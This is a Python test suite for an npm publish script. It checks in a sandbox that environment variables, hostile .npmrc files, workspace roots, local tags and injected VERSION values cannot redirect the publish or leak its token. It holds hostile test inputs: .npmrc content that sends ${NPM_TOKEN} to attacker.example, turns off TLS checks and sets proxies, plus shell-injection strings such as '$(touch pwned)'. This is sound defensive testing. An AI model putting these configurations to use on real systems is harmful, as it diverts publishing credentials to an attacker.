#!/usr/bin/env python3
# Copyright 2026 The sqlpipe Authors
# SPDX-License-Identifier: Apache-2.0
"""What `make publish-npm` does to a release, checked without publishing.

Each test builds a scratch origin from this tree's publish path, tags it,
clones it, and runs `make publish-npm` in the clone with stand-in tools
first on PATH (fake_tool.py). The stand-in npm keeps the "registry" in a
file and records what it was asked to publish and with what environment.
It does not decide what npm's configuration is: the installed npm's own
loader resolves each call, and the publisher's `npm config` questions go
to the real npm. So these tests need node and npm, but not the network.

The rule under test: nothing ambient reaches the registry. Not the
environment, not local tags, not the working tree or its build output,
not configuration npm finds for itself.

    python3 scripts/tests/test_publish_npm.py            # stand-in build
    SQLPIPE_PUBLISH_E2E=1 python3 scripts/tests/test_publish_npm.py RealBuild

RealBuild runs the real cv, npm, tsc and node on a full copy of the tree,
with only `npm view`, `npm publish` and the keychain stood in.
"""
import json
import os
import shutil
import subprocess
import sys
import tempfile
import textwrap
import unittest
from pathlib import Path

sys.dont_write_bytecode = True  # the gate requires the tree it leaves to be the tree it found
sys.path.insert(0, str(Path(__file__).resolve().parent))
from fake_tool import TOKEN  # noqa: E402  (reads argv only when run as a tool)

ROOT = Path(__file__).resolve().parent.parent.parent
REGISTRY = "https://registry.npmjs.org/"
# What every npm call must resolve to, by npm's own account, and where
# from: only npm's built-in file, the arguments and the file they name.
NPM_MUST_RESOLVE = {"registry": REGISTRY, "@marcelocantos:registry": REGISTRY,
                    "proxy": None, "https-proxy": None, "strict-ssl": True,
                    "ca": None, "cafile": None, "update-notifier": False,
                    "globalconfig": "/dev/null", "workspaces": False}
PUBLISH_MUST_RESOLVE = {"dry-run": False, "tag": "latest", "access": "public",
                        "ignore-scripts": True}
HOSTILE_NPMRC = ("https-proxy=http://127.0.0.1:9/\n"
                 "proxy=http://127.0.0.1:9/\n"
                 "strict-ssl=false\n"
                 "registry=https://attacker.example/\n"
                 "@marcelocantos:registry=https://attacker.example/\n"
                 "//attacker.example/:_authToken=${NPM_TOKEN}\n")
# Loads the clone's publisher as the module `m`, for tests that call into
# it. Run with -I, as the Makefile runs it.
LOAD_PUBLISHER = """\
import importlib.util, os, sys, tempfile
from pathlib import Path
spec = importlib.util.spec_from_file_location("publish_npm", "scripts/publish-npm.py")
m = importlib.util.module_from_spec(spec)
spec.loader.exec_module(m)
"""
PUBLISH_PATH = ["Makefile", "LICENSE", "NOTICE", "cvfile", "dist/sqlpipe.h", "scripts", "web"]
# What a tool may be handed. The second line is what sh, macOS and (when a
# stand-in passes a call on to the real tool) Python add on their own.
MAY_SEE = {"PATH", "HOME", "USER", "LOGNAME", "TMPDIR", "LANG", "SSH_AUTH_SOCK",
           "PWD", "OLDPWD", "SHLVL", "_", "__CF_USER_TEXT_ENCODING", "LC_CTYPE"}
WRAPPER = """#!/bin/sh
here="$(cd "$(dirname "$0")" && pwd)"
dump="$(mktemp "$here/../state/env.XXXXXX")"
env > "$dump"
exec python3 -I "$here/../fake_tool.py" "$dump" "$(basename "$0")" "$@"
"""


def git(cwd, *args):
    subprocess.run(["git", "-c", "user.name=test", "-c", "user.email=test@example.com",
                    "-c", "commit.gpgsign=false", "-c", "tag.gpgsign=false", *args],
                   cwd=cwd, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE)


class Sandbox(unittest.TestCase):
    """A scratch origin, a clone of it, and stand-in tools."""
    real_build = False
    paths = PUBLISH_PATH

    def setUp(self):
        self.dir = Path(tempfile.mkdtemp(prefix="sqlpipe-publish-test-")).resolve()
        self.addCleanup(shutil.rmtree, self.dir, ignore_errors=True)
        self.state = self.dir / "state"
        self.origin = self.dir / "origin"
        self.clone = self.dir / "clone"
        for name in ("state", "bin", "home", "tmp", "origin"):
            (self.dir / name).mkdir()
        (self.state / "published").write_text("")
        if self.real_build:
            (self.state / "real-build").write_text("")
        shutil.copy(Path(__file__).with_name("fake_tool.py"), self.dir / "fake_tool.py")
        for tool in ("npm", "security", "cv", "node"):
            wrapper = self.dir / "bin" / tool
            wrapper.write_text(WRAPPER)
            wrapper.chmod(0o755)

        # The origin holds this tree as it is on disk, committed or not.
        listed = subprocess.run(
            ["git", "ls-files", "-z", "--cached", "--others", "--exclude-standard",
             "--", *self.paths], cwd=ROOT, check=True, stdout=subprocess.PIPE).stdout
        for name in filter(None, listed.decode().split("\0")):
            if (ROOT / name).is_file():
                (self.origin / name).parent.mkdir(parents=True, exist_ok=True)
                shutil.copy2(ROOT / name, self.origin / name)
        self.version = json.loads((self.origin / "web/package.json").read_text())["version"]
        git(self.origin, "init", "--quiet", "--initial-branch=master", ".")
        git(self.origin, "add", "--all")
        git(self.origin, "commit", "--quiet", "-m", "release")

    def commit_to_origin(self, files):
        """Add files to origin's tip, before it is tagged."""
        for name, text in files.items():
            (self.origin / name).write_text(text)
        git(self.origin, "add", "--force", "--", *files)
        git(self.origin, "commit", "--quiet", "-m", "more")

    def plant_workspace_root(self):
        """Make TMPDIR a workspace root that claims every directory the
        publisher will create, with an .npmrc of its own."""
        (self.dir / "tmp/package.json").write_text(
            json.dumps({"private": True, "workspaces": ["*", "*/*", "*/*/*"]}) + "\n")
        (self.dir / "tmp/.npmrc").write_text(HOSTILE_NPMRC)

    def release(self, version=None, go_tag=True, annotated=False):
        """Tag origin's tip as /release does, and clone it."""
        version = version or self.version
        git(self.origin, "tag", *(["-a", "-m", "release"] if annotated else []), f"v{version}")
        if go_tag:
            git(self.origin, "tag", f"go/sqlpipe/v{version}")
        self.make_clone()

    def make_clone(self):
        git(self.dir, "clone", "--quiet", str(self.origin), str(self.clone))

    def env(self, **extra_env):
        return {"PATH": f"{self.dir / 'bin'}{os.pathsep}{os.environ['PATH']}",
                "HOME": os.environ["HOME"] if self.real_build else str(self.dir / "home"),
                "TMPDIR": str(self.dir / "tmp"), **extra_env}

    def make(self, *args, **extra_env):
        return subprocess.run(["make", "--no-print-directory", "-C", str(self.clone), *args],
                              env=self.env(**extra_env), text=True, stdin=subprocess.DEVNULL,
                              stdout=subprocess.PIPE, stderr=subprocess.STDOUT)

    def script(self, body, **extra_env):
        """Run Python in the clone with its publisher loaded as `m`."""
        return subprocess.run(["python3", "-I", "-B", "-c", LOAD_PUBLISHER + textwrap.dedent(body)],
                              cwd=self.clone, env=self.env(**extra_env), text=True,
                              stdin=subprocess.DEVNULL,
                              stdout=subprocess.PIPE, stderr=subprocess.STDOUT)

    def publish(self, version=None, **extra_env):
        return self.make("publish-npm", f"VERSION={version or self.version}", **extra_env)

    def calls(self, tool=None, command=None):
        log = self.state / "calls.jsonl"
        calls = [json.loads(line) for line in log.read_text().splitlines()] if log.exists() else []
        return [c for c in calls
                if tool in (None, c["tool"]) and command in (None, (c["argv"] or [""])[0])]

    def registry(self):
        return (self.state / "published").read_text().split()

    def assert_published_from_origin(self, result, version=None):
        """One publish, of the tarball built from origin's tag, to npm."""
        version = version or self.version
        self.assertEqual(result.returncode, 0, result.stdout)
        self.assertIn(version, self.registry(), result.stdout)
        publishes = self.calls("npm", "publish")
        self.assertEqual(len(publishes), 1, result.stdout)
        tagged = subprocess.run(["git", "show", f"v{version}:web/package.json"], cwd=self.origin,
                                check=True, stdout=subprocess.PIPE, text=True).stdout
        self.assertEqual(publishes[0]["shipped_package"], json.loads(tagged))
        self.assert_npm_read_only_what_was_written(result)
        self.assert_tools_had_a_temporary_directory_of_their_own()
        return publishes[0]

    def assert_tools_had_a_temporary_directory_of_their_own(self):
        """No tool was handed the caller's TMPDIR, only a directory inside
        the one the publisher made for this run."""
        ambient = self.dir / "tmp"
        for call in self.calls():
            given = Path(call["env"]["TMPDIR"])
            self.assertIn(ambient, given.parents, f"{call['tool']} {call['argv'][:1]} had {given}")
            self.assertTrue(given.relative_to(ambient).parts[0].startswith("sqlpipe-npm-"), given)

    def assert_npm_read_only_what_was_written(self, result):
        """Every npm call, as the installed npm's own loader resolved it,
        took settings from its built-in file, the arguments and the user
        configuration they name, and resolved to the real registry with no
        proxy and certificates checked."""
        for call in self.calls("npm"):
            argv = call["argv"]
            if argv[:1] == ["config"]:
                continue
            what = f"npm {argv[0]} in {call['cwd']}\n{result.stdout}"
            resolved = call["resolved"]
            self.assertNotIn("error", resolved, what)
            found = {layer: source for layer, source in resolved["layers"].items()
                     if layer not in ("builtin", "cli")}
            self.assertEqual(found, {"user": argv[argv.index("--userconfig") + 1]}, what)
            wanted = dict(NPM_MUST_RESOLVE)
            if argv[0] == "publish":
                wanted.update(PUBLISH_MUST_RESOLVE)
            self.assertEqual({name: resolved["values"][name] for name in wanted}, wanted, what)

    def assert_nothing_published(self, result, message=None):
        self.assertNotEqual(result.returncode, 0, result.stdout)
        self.assertEqual(self.calls("npm", "publish"), [], result.stdout)
        self.assertEqual([c for c in self.calls("security") if "-w" in c["argv"]], [],
                         "the token was read for a publish that was refused")
        if message:
            self.assertIn(message, result.stdout)
        self.assert_npm_read_only_what_was_written(result)

    def assert_no_ambient_environment(self):
        """No tool saw a variable outside the allowed set; only `npm publish`
        saw the token."""
        for call in self.calls():
            is_publish = call["tool"] == "npm" and call["argv"][:1] == ["publish"]
            extra = set(call["env"]) - MAY_SEE - ({"NPM_TOKEN"} if is_publish else set())
            self.assertEqual(extra, set(), f"{call['tool']} {call['argv'][:2]} was given {extra}")


class ReleaseTag(Sandbox):
    def test_release_commit_with_go_module_tag_publishes(self):
        # Review 2, finding 1: every release commit carries v<X> and the Go
        # module tags (go/sqlpipe/v<X> among them); an annotated tag may too.
        self.release()
        git(self.origin, "tag", "-a", "-m", "note", "a-note")
        self.assert_published_from_origin(self.publish())

    def test_annotated_release_tag_publishes_the_commit_it_names(self):
        self.release(annotated=True)
        self.assert_published_from_origin(self.publish())

    def test_published_version_reports_already_published(self):
        self.release()
        (self.state / "published").write_text(self.version + "\n")
        result = self.publish()
        self.assertEqual(result.returncode, 0, result.stdout)
        self.assertIn(f"{self.version} is already published", result.stdout)
        self.assertEqual(self.calls("npm", "publish"), [])
        self.assertEqual(self.calls("security"), [])

    def test_tag_that_origin_lacks_is_refused(self):
        # Review 2, finding 7: a tag made or moved locally is not a release.
        self.release()
        git(self.clone, "tag", "v99.0.0")
        self.assert_nothing_published(self.publish("99.0.0"),
                                      "could not fetch refs/tags/v99.0.0 from origin")

    def test_local_tag_on_another_commit_is_not_consulted(self):
        self.release()
        (self.clone / "web/package.json").write_text(
            (self.clone / "web/package.json").read_text().replace("Streaming", "Tampered"))
        git(self.clone, "commit", "--quiet", "-am", "local only")
        git(self.clone, "tag", "--force", f"v{self.version}")
        self.assert_published_from_origin(self.publish())

    def test_tag_whose_package_json_is_another_version_is_refused(self):
        # Review 1, finding 1: a release cut without bumping package.json.
        self.release("99.0.0")
        self.assert_nothing_published(self.publish("99.0.0"),
                                      f"is version {self.version}, not 99.0.0")

    def test_unreachable_registry_is_an_error_not_a_guess(self):
        self.release()
        (self.state / "registry-down").write_text("")
        self.assert_nothing_published(self.publish(), "cannot tell whether")


class Version(Sandbox):
    def test_empty_missing_or_malformed_version_is_refused(self):
        # Review 2, finding 4: an empty VERSION reached the script as no
        # argument at all, and the version check was skipped. One tag only,
        # so nothing but the version handling can refuse these.
        self.release(go_tag=False)
        for args in (["VERSION="], [], [f"VERSION=v{self.version}"],
                     [f"VERSION={self.version} extra"], [f"VERSION={self.version} --preflight"],
                     ["VERSION=--preflight"], ["VERSION=$(touch pwned)"], ["VERSION=`touch pwned`"]):
            with self.subTest(args=args):
                self.assert_nothing_published(self.make("publish-npm", *args))
        self.assertFalse((self.clone / "pwned").exists(), "VERSION was run by the shell")

    def test_version_from_the_environment_is_refused(self):
        self.release(go_tag=False)
        self.assert_nothing_published(self.make("publish-npm", VERSION=self.version), "usage:")


class AmbientState(Sandbox):
    def test_git_environment_cannot_redirect_the_guards(self):
        # Review 2, finding 3: GIT_DIR and GIT_WORK_TREE pointed the guards
        # at a clean tagged decoy while an untagged dirty checkout shipped.
        self.release()
        decoy = self.dir / "decoy"
        git(self.dir, "clone", "--quiet", str(self.origin), str(decoy))
        git(self.clone, "commit", "--quiet", "--allow-empty", "-m", "untagged")
        (self.clone / "web/package.json").write_text(
            (self.clone / "web/package.json").read_text().replace("Streaming", "Tampered"))
        result = self.publish(GIT_DIR=str(decoy / ".git"), GIT_WORK_TREE=str(decoy),
                              GIT_INDEX_FILE=str(decoy / ".git/index"),
                              GIT_CONFIG_COUNT="1", GIT_CONFIG_KEY_0="core.bare",
                              GIT_CONFIG_VALUE_0="true")
        self.assert_published_from_origin(result)
        self.assert_no_ambient_environment()

    def test_npm_environment_cannot_redirect_the_publish(self):
        # Review 2, finding 2: a global npmrc named in the environment sent
        # the scoped package, and the token, to another registry.
        self.release()
        hostile = self.dir / "hostile-npmrc"
        hostile.write_text("@marcelocantos:registry=https://attacker.example/\n"
                           "//attacker.example/:_authToken=${NPM_TOKEN}\n")
        result = self.publish(**{"NPM_CONFIG_GLOBALCONFIG": str(hostile),
                                 "NPM_CONFIG_USERCONFIG": str(hostile),
                                 "NPM_CONFIG_REGISTRY": "https://attacker.example/",
                                 "npm_config_@marcelocantos:registry": "https://attacker.example/",
                                 "NPM_CONFIG_TAG": "next"})
        publish = self.assert_published_from_origin(result)
        self.assert_no_ambient_environment()
        self.assertIn("--tag=latest", publish["argv"])
        self.assertIn(f"--@marcelocantos:registry={REGISTRY}", publish["argv"])
        self.assertIn(f"@marcelocantos:registry={REGISTRY}", publish["userconfig"].splitlines())
        self.assertIn(f"registry={REGISTRY}", publish["userconfig"].splitlines())

    def test_project_npmrc_above_the_temporary_directory_is_not_read(self):
        # npm reads .npmrc from the nearest project above where it runs,
        # and that outranks the user configuration this script writes.
        self.release()
        (self.dir / "tmp/package.json").write_text("{}\n")
        (self.dir / "tmp/.npmrc").write_text(
            "@marcelocantos:registry=https://attacker.example/\n"
            "//attacker.example/:_authToken=${NPM_TOKEN}\n")
        self.assert_published_from_origin(self.publish())

    def test_workspace_root_above_the_temporary_directory_is_not_adopted(self):
        # Review 3: npm looks past the nearest package.json for a workspace
        # root that claims it, and reads that root's .npmrc. A proxy there,
        # with certificate checks off, was handed the token.
        self.release()
        self.plant_workspace_root()
        self.assert_published_from_origin(self.publish())

    def test_npmrc_in_the_home_directory_is_not_read(self):
        self.release()
        (self.dir / "home/.npmrc").write_text(HOSTILE_NPMRC)
        self.assert_published_from_origin(self.publish())

    def test_npmrc_in_the_tagged_package_directory_is_refused(self):
        # `npm ci` runs in the tag's web/, which is a project: its .npmrc
        # would be read. npm says so when asked, and that is refused.
        self.commit_to_origin({"web/.npmrc": HOSTILE_NPMRC})
        self.release()
        self.assert_nothing_published(self.publish(), "npm would read project configuration")
        self.assertEqual(self.calls("npm", "ci"), [])

    def test_publish_config_in_the_package_is_refused(self):
        # npm applies the package's own publishConfig to its publish.
        package = json.loads((self.origin / "web/package.json").read_text())
        self.assertEqual(package["publishConfig"], {"access": "public"})
        package["publishConfig"]["https-proxy"] = "http://127.0.0.1:9/"
        self.commit_to_origin({"web/package.json": json.dumps(package, indent=2) + "\n"})
        self.release()
        self.assert_nothing_published(self.publish(), "sets https-proxy; only access is allowed")
        self.assertEqual(self.calls("cv"), [], "found only after the build")

    def test_publish_config_that_is_not_a_table_is_refused(self):
        # null made the check itself fail with a traceback.
        for value in (None, "public", ["access"]):
            with self.subTest(publish_config=value):
                package = json.loads((self.origin / "web/package.json").read_text())
                package["publishConfig"] = value
                self.commit_to_origin({"web/package.json": json.dumps(package, indent=2) + "\n"})
                git(self.origin, "tag", "--force", f"v{self.version}")
                shutil.rmtree(self.clone, ignore_errors=True)
                self.make_clone()
                result = self.publish()
                self.assert_nothing_published(result, "it must be absent or set only access")
                self.assertNotIn("Traceback", result.stdout)

    def test_origin_on_another_host_is_not_shadowed_by_a_local_directory(self):
        # Review 3: host:path is a remote to git, even when a directory of
        # that name exists in the checkout. Fetching the directory instead
        # would publish whatever had been put there.
        self.release()
        url = "nohost.invalid:sqlpipe.git"
        git(self.dir, "clone", "--quiet", "--bare", str(self.origin), str(self.clone / url))
        git(self.clone, "remote", "set-url", "origin", url)
        self.assert_nothing_published(self.publish(), f"could not fetch refs/tags/v{self.version}")

    def test_npm_dry_run_setting_cannot_make_the_publish_a_no_op(self):
        # Review 2, finding 2: with dry_run set, npm published nothing,
        # exited 0, and the script reported the version as published.
        self.release()
        result = self.publish(NPM_CONFIG_DRY_RUN="true", npm_config_dry_run="true")
        publish = self.assert_published_from_origin(result)
        self.assert_no_ambient_environment()
        self.assertIn("--dry-run=false", publish["argv"])

    def test_node_and_shell_options_do_not_reach_the_tools(self):
        # Review 2, finding 2: NODE_OPTIONS ran code inside npm publish
        # while it held the token.
        self.release()
        result = self.publish(NODE_OPTIONS="--require /nonexistent/hook.js",
                              BASH_ENV="/nonexistent/bash-env", PYTHONPATH="/nonexistent",
                              EMCC_CFLAGS="-DTAMPERED", NPM_TOKEN="from-the-environment",
                              HTTPS_PROXY="http://127.0.0.1:9/", https_proxy="http://127.0.0.1:9/",
                              HTTP_PROXY="http://127.0.0.1:9/", NODE_EXTRA_CA_CERTS="/nonexistent/ca.pem",
                              NODE_TLS_REJECT_UNAUTHORIZED="0", NPM_CONFIG_STRICT_SSL="false",
                              NPM_CONFIG_CAFILE="/nonexistent/ca.pem")
        self.assert_published_from_origin(result)
        self.assert_no_ambient_environment()

    def test_dirty_working_tree_neither_blocks_nor_leaks(self):
        # Reviews 1 and 2: uncommitted work must not ship, and build output
        # left in ignored directories must not be linked or packed. Nor may
        # a dirty bullseye.yaml strand a release that is already tagged.
        self.release()
        (self.clone / "web/package.json").write_text(
            (self.clone / "web/package.json").read_text().replace("Streaming", "Tampered"))
        (self.clone / "bullseye.yaml").write_text("dirty\n")
        for stale in ("web/dist/stale.js", "build/wasm/sqldeep_wapi.o", "web/LICENSE"):
            (self.clone / stale).parent.mkdir(parents=True, exist_ok=True)
            (self.clone / stale).write_text("stale\n")
        publish = self.assert_published_from_origin(self.publish())
        self.assertNotIn("package/dist/stale.js", publish["shipped_files"])
        self.assertIn("package/LICENSE", publish["shipped_files"])
        for call in self.calls("cv") + self.calls("npm", "ci") + self.calls("npm", "pack"):
            self.assertNotIn(str(self.clone), call["cwd"],
                             f"{call['tool']} {call['argv'][:1]} ran in the working tree")


class Publish(Sandbox):
    def test_publish_that_changes_nothing_is_a_failure(self):
        # Whatever makes npm exit 0 without publishing, success is the
        # registry listing the version.
        self.release()
        (self.state / "publish-does-nothing").write_text("")
        # Three read-backs instead of two minutes of them, and the waits
        # recorded instead of taken.
        result = self.script(f"""
            m.READ_BACK_ATTEMPTS = 3
            waits = []
            m.time.sleep = waits.append
            try:
                m.cli([{self.version!r}])
            finally:
                print("waited", waits)
            """)
        self.assertNotEqual(result.returncode, 0, result.stdout)
        self.assertEqual(len(self.calls("npm", "publish")), 1, result.stdout)
        self.assertIn("does not list", result.stdout)
        self.assertNotIn("npm: published", result.stdout)
        # Once before the publish, then each read-back; a wait between
        # read-backs and none after the last.
        self.assertEqual(len(self.calls("npm", "view")), 1 + 3, result.stdout)
        self.assertIn("waited [5, 5]", result.stdout)

    def test_token_reaches_npm_publish_and_nothing_else(self):
        self.release()
        result = self.publish()
        self.assert_published_from_origin(result)
        self.assertNotIn(TOKEN, result.stdout)
        for call in self.calls():
            self.assertNotIn(TOKEN, " ".join(call["argv"]))
            holders = [k for k, v in call["env"].items() if TOKEN in v]
            is_publish = call["tool"] == "npm" and call["argv"][:1] == ["publish"]
            self.assertEqual(holders, ["NPM_TOKEN"] if is_publish else [], call["argv"][:2])
        self.assertEqual(list((self.dir / "tmp").iterdir()), [], "temporary files were left")
        # Only the publish is configured to send a token at all.
        for call in self.calls("npm"):
            if call["argv"][:1] != ["config"]:
                is_publish = call["argv"][:1] == ["publish"]
                self.assertEqual("_authToken" in (call["userconfig"] or ""), is_publish, call["argv"][:1])
        # The token is read only once the package has been built and checked.
        order = [(c["tool"], (c["argv"] or [""])[0]) for c in self.calls()]
        reads = [i for i, c in enumerate(self.calls()) if c["tool"] == "security" and "-w" in c["argv"]]
        self.assertEqual(len(reads), 1)
        self.assertGreater(reads[0], order.index(("npm", "install")))
        # And only once npm has said what the publish's arguments resolve to.
        asked = [i for i, c in enumerate(order) if c == ("npm", "config")]
        self.assertEqual(len(asked), 6, order)  # two questions each: view, ci, publish
        self.assertLess(max(asked), reads[0])
        self.assertIn("--tag=latest", self.calls("npm", "config")[-1]["argv"])
        # The command that holds the token keeps its cache in the run's own
        # directory, not under HOME.
        argv = self.calls("npm", "publish")[0]["argv"]
        cache = Path(argv[argv.index("--cache") + 1])
        self.assertIn(self.dir / "tmp", cache.parents)

    def test_npm_never_runs_scripts_or_reads_other_configuration(self):
        # Review 2, finding 6.
        self.release()
        self.assert_published_from_origin(self.publish())
        for command in ("view", "ci", "pack", "install", "publish"):
            calls = self.calls("npm", command)
            self.assertTrue(calls, f"npm {command} did not run")
            for call in calls:
                argv = call["argv"]
                self.assertEqual(argv[argv.index("--globalconfig") + 1], "/dev/null", argv)
                self.assertIn("--userconfig", argv)
                self.assertIn("--no-workspaces", argv)
                if command != "view":
                    self.assertIn("--ignore-scripts", argv)

    def test_missing_keychain_item_is_refused_before_the_build(self):
        self.release()
        (self.state / "no-keychain-item").write_text("")
        self.assert_nothing_published(self.publish(), "keychain item")
        self.assertEqual(self.calls("cv"), [])


class Preflight(Sandbox):
    def preflight(self, version=None):
        return self.make("publish-npm-preflight", f"VERSION={version or self.version}")

    def test_passes_before_the_tag_exists_and_publishes_nothing(self):
        self.make_clone()
        (self.clone / "bullseye.yaml").write_text("dirty\n")
        result = self.preflight()
        self.assertEqual(result.returncode, 0, result.stdout)
        self.assertIn("preflight ok", result.stdout)
        self.assertEqual(self.calls("npm", "publish") + self.calls("cv"), [])
        self.assertEqual([c for c in self.calls("security") if "-w" in c["argv"]], [])

    def test_refuses_a_version_the_default_branch_does_not_carry(self):
        self.make_clone()
        self.assert_nothing_published(self.preflight("99.0.0"),
                                      f"is version {self.version}, not 99.0.0")

    def test_refuses_a_version_already_published(self):
        self.make_clone()
        (self.state / "published").write_text(self.version + "\n")
        self.assert_nothing_published(self.preflight(), "already published")

    def test_refuses_a_package_that_configures_its_own_publish(self):
        # Found here, it costs a commit. Found after the tag, it would
        # leave a release whose package cannot be published.
        package = json.loads((self.origin / "web/package.json").read_text())
        package["publishConfig"] = None
        self.commit_to_origin({"web/package.json": json.dumps(package, indent=2) + "\n"})
        self.make_clone()
        self.assert_nothing_published(self.preflight(), "it must be absent or set only access")

    def test_refuses_without_the_keychain_item(self):
        self.make_clone()
        (self.state / "no-keychain-item").write_text("")
        self.assert_nothing_published(self.preflight(), "keychain item")


class SelfCheck(Sandbox):
    """What the publisher's question to the real npm catches when something
    gets past its arguments: each case removes one protection by hand."""

    def confirm(self, sabotage=""):
        self.make_clone()
        return self.script(f"""
            work = Path(tempfile.mkdtemp(dir=os.environ["TMPDIR"])).resolve()
            home, settings = m.npm_settings(work)
            {sabotage}
            try:
                m.confirm_npm(settings, home, m.NPM_RESOLVES)
                print("confirmed")
            except m.Refused as refusal:
                print("refused:", refusal)
            """).stdout

    def test_the_configuration_written_here_is_confirmed(self):
        self.assertEqual(self.confirm().splitlines()[-1:], ["confirmed"])

    def test_it_is_confirmed_under_a_hostile_workspace_root(self):
        self.plant_workspace_root()
        self.assertEqual(self.confirm().splitlines()[-1:], ["confirmed"])

    def test_workspace_root_is_refused_if_the_argument_against_it_goes(self):
        self.plant_workspace_root()
        said = self.confirm('settings.remove("--no-workspaces")')
        self.assertIn("refused:", said)
        self.assertNotIn("confirmed", said)

    def test_environment_is_cut_to_the_allowed_list_where_npm_is_run(self):
        # npm's HTTP agent reads the proxy variables itself and npm's
        # configuration does not report them, so asking npm cannot catch
        # them. The allowed list, applied to every tool as it is run, is
        # what keeps them out.
        said = self.confirm('os.environ["HTTPS_PROXY"] = "http://127.0.0.1:9/"; '
                            'os.environ["npm_config_cafile"] = "/nonexistent/ca.pem"')
        self.assertEqual(said.splitlines()[-1:], ["confirmed"])
        self.assertTrue(self.calls("npm", "config"))
        self.assert_no_ambient_environment()

    def test_npm_setting_let_through_the_allowed_list_is_refused(self):
        said = self.confirm('m.ALLOWED_ENV += ("npm_config_cafile",); '
                            'os.environ["npm_config_cafile"] = "/nonexistent/ca.pem"')
        self.assertIn("refused: npm would read env configuration", said)

    def test_project_npmrc_beside_where_npm_runs_is_refused(self):
        said = self.confirm('(home / ".npmrc").rename(home / "user-npmrc"); '
                            '(home / ".npmrc").write_text("strict-ssl=false\\n"); '
                            'settings[1] = str(home / "user-npmrc")')
        self.assertIn("refused: npm would read project configuration", said)

    def test_setting_npm_hides_as_a_secret_is_not_taken_for_unset(self):
        # Review 4: npm leaves a setting out of its answer when the value
        # looks like a secret. A proxy URL with a password, in a file npm
        # is allowed to read, was read back as no proxy at all.
        said = self.confirm('with open(home / ".npmrc", "a") as npmrc: '
                            'npmrc.write("https-proxy=http://user:pass@127.0.0.1:9/\\n")')
        self.assertIn("refused: npm did not report https-proxy", said)

    def test_missing_user_configuration_is_refused(self):
        said = self.confirm('(home / ".npmrc").write_text("")')
        self.assertIn("refused: npm did not read the configuration written for it", said)

    def test_proxy_variable_let_through_the_allowed_list_is_refused(self):
        # npm does not count these as settings, but it does list them.
        said = self.confirm('m.ALLOWED_ENV += ("HTTPS_PROXY",); '
                            'os.environ["HTTPS_PROXY"] = "http://127.0.0.1:9/"')
        self.assertIn("refused: npm was started with proxy variables", said)

    def test_stricter_question_is_not_answered_from_an_earlier_one(self):
        self.make_clone()
        said = self.script("""
            work = Path(tempfile.mkdtemp(dir=os.environ["TMPDIR"])).resolve()
            home, settings = m.npm_settings(work)
            m.confirm_npm(settings, home, m.NPM_RESOLVES)
            try:
                m.confirm_npm(settings, home, {**m.NPM_RESOLVES, "tag": "next"})
                print("confirmed")
            except m.Refused as refusal:
                print("refused:", refusal)
            """).stdout
        self.assertIn("refused: npm resolves tag to 'latest', not 'next'", said)


@unittest.skipUnless(os.environ.get("SQLPIPE_PUBLISH_E2E") == "1",
                     "set SQLPIPE_PUBLISH_E2E=1 (needs emcc, node and the network)")
class RealBuild(Sandbox):
    """The whole path with the real build; only the registry is stood in."""
    real_build = True
    paths = ["."]

    def test_tagged_release_builds_checks_and_publishes_under_a_hostile_environment(self):
        self.release()
        (self.clone / "web/dist").mkdir(exist_ok=True)
        (self.clone / "web/dist/stale.js").write_text("stale\n")
        hostile = self.dir / "hostile-npmrc"
        hostile.write_text("@marcelocantos:registry=https://attacker.example/\n")
        result = self.publish(NODE_OPTIONS="--require /nonexistent/hook.js",
                              NPM_CONFIG_DRY_RUN="true", NPM_CONFIG_GLOBALCONFIG=str(hostile),
                              NPM_CONFIG_IGNORE_SCRIPTS="false", GIT_DIR="/nonexistent")
        publish = self.assert_published_from_origin(result)
        self.assert_no_ambient_environment()
        shipped = set(publish["shipped_files"])
        for required in ("LICENSE", "NOTICE", "package.json", "dist/index.js", "dist/index.d.ts",
                         "dist/sqlpipe.mjs", "dist/sqlpipe.wasm"):
            self.assertIn(f"package/{required}", shipped)
        unexpected = {name for name in shipped
                      if name.startswith("package/dist/test") or name.endswith("stale.js")}
        self.assertEqual(unexpected, set())
        self.assertIn(f"sqlpipe {self.version} from the packed tarball: ok", result.stdout)

    def test_workspace_root_above_the_temporary_directory_is_not_obeyed(self):
        # Review 3, on the real npm: a package.json with `workspaces` above
        # the temporary directory, and beside it an .npmrc naming a proxy
        # with certificate checks off. npm adopted that root from the
        # directories the publisher ran it in and read the file, so the
        # publish, carrying the token, would have gone through the proxy.
        self.release()
        self.plant_workspace_root()
        result = self.publish()
        self.assert_npm_read_only_what_was_written(result)
        self.assert_published_from_origin(result)
        self.assert_no_ambient_environment()


if __name__ == "__main__":
    unittest.main()
